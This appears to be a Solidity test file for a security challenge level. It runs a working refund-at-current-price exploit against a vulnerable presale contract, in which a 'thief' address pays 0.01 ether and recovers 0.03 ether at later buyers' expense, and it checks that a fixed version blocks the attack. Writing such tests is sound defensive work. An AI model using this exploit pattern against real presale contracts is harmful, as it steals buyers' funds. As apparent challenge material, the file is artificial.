// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Presale} from "../src/Presale.sol";
import {PresaleFixed} from "../src/PresaleFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IP { function buy() external payable; function refund() external; function price() external view returns (uint256); }
contract Level_T3_02_Test {
    address thief = address(0xBAD);
    receive() external payable {}
    function _buy(IP p, address w) internal { uint256 c = p.price(); vm.deal(w, c); vm.prank(w); p.buy{value: c}(); }
    function _exploit(IP p) internal { _buy(p, thief); for (uint160 i = 1; i <= 20; i++) _buy(p, address(0x1000 + i)); vm.prank(thief); p.refund(); }
    function _deploy(bool f) internal returns (IP p) { p = f ? IP(address(new PresaleFixed())) : IP(address(new Presale())); }
    function test_exploitWorksOnVulnerable() public { IP p = _deploy(false); _exploit(p); require(thief.balance == 0.03 ether, "paid 0.01, refunded 0.03"); address last = address(0x1000 + 20); vm.prank(last); p.refund(); require(last.balance < 0.030 ether, "paid 0.030, refunded less"); }
    function test_exploitFailsOnFixed() public { IP p = _deploy(true); _exploit(p); require(thief.balance == 0.01 ether, "refund = what was paid"); address last = address(0x1000 + 20); vm.prank(last); p.refund(); require(last.balance == 0.030 ether, "refund = what was paid"); }
    function _normal(IP p) internal { address u = address(0xB0B); _buy(p, u); vm.prank(u); p.refund(); require(u.balance == 0.01 ether, "refunded"); _buy(p, u); _buy(p, address(0xC0C)); (bool ok, ) = address(p).call(abi.encodeWithSignature("finalize()")); require(ok && address(p).balance == 0, "owner collects"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
